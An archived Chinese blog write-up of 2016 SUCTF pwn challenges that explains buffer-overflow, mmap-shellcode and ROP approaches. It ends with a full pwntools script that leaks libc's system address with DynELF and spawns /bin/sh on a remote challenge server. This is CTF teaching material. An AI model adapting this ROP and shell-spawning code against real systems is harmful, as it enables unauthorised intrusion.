---
title: 2016-SUCTF-PWN-Writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2016-SUCTF-Writeup-pwn.html
published_at: '2016-11-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 做了SUCTF的pwn 记录一下
license: 版权归原作者所有
content_hash: sha256:d1b945578683f7a1ca4b48cc6317ec6dd39998b0faf535dcf00357262dbff312
---

> **原文标题**：2016-SUCTF-PWN-Writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2016-SUCTF-Writeup-pwn.html>
> **发布日期**：2016-11-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20161113

题目我已经打包好了放在百度云
[链接](http://pan.baidu.com/s/1pL6gMZh)

# 这是你的hello pwn

这题是一个基础题，，只要绕过check，输入key - - ‘zhimakaimen’，就可以继续输入payload，然后覆盖到到关键函数

[![](./images/01.jpg)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/16-suctf-01.jpg)

就能得到flag了

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/16-suctf-02.jpg)

# 再来一发

这个题目比上个题目差在了一个地方，上个题目的getflag，是能直接getflag的，然而这个题目getflag是调用了system，这意味着我们可以在调用了system之后，可以在bss段写入/bin/sh起shell

[![](./images/03.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/16-suctf-03.jpg)

# pwn300

我本来在这个题目卡住了来着，在joker师傅的教导下学习了一下mmap的函数的利用。
[![](./images/04.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/25929931.jpg)
分析的时候发现这个程序是静态编译的，所以我们可以利用一下mmap函数。
mmap函数可以分出一段内存，这断内存的数据是可执行的，那么我们可以将shellcode写入这段内存，然后去getshell
[![](./images/05.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/7110208.jpg)

# simple

这个题目的思路是通过DynELF去leak system函数地址，然后我们通过写入/bin/sh起shell

这个题目只比pwn200多了一个leak sysytem函数的步骤。

```python
# -*-coding:utf-8-*-
from pwn import *
#r = remote("106.75.84.74", 10001)#pwn
r = remote("23.106.148.10",20000)#pwn
#r = process("./pwnme")
#context.log_level = "debug"
write_plt = 0x00000000004004B0
read_plt = 0x00000000004004D0
main = 0x0000000004005F6
bss = 0x000000000600a70 + 0x100
pop_rdi_ret = 0x00000000004006c3
pop_rsi_pop_r15_ret = 0x00000000004006c1
#rdx === 0x100
def leak(addr):
    r.recvuntil("luck!\n")
    payload = "a"*0x28
    payload += p64(pop_rdi_ret)
    payload += p64(0x1)
    payload += p64(pop_rsi_pop_r15_ret)
    payload += p64(addr)
    payload += p64(0x6161616161616161)
    payload += p64(write_plt)
    payload += p64(main)
    r.sendline(payload)
    data = r.recv(8)
    return data
d = DynELF(leak, main, elf=ELF('./simple'))
system_addr = d.lookup('system', 'libc')
print "[*] system addr:{0}".format(hex(system_addr))
r.recvuntil("luck!\n")
payload = "a" * 0x28
payload += p64(pop_rdi_ret)
payload += p64(0x0)
payload += p64(pop_rsi_pop_r15_ret)
payload += p64(bss)
payload += p64(0x6161616161616161)
payload += p64(read_plt)
payload += p64(main)
r.sendline(payload)
r.sendline("/bin/sh")
r.recvuntil("luck!\n")
payload = "a" * 0x28
payload += p64(pop_rdi_ret)
payload += p64(bss)
payload += p64(system_addr)
r.sendline(payload)
r.interactive()
```

EOFCHECKSUM_OK
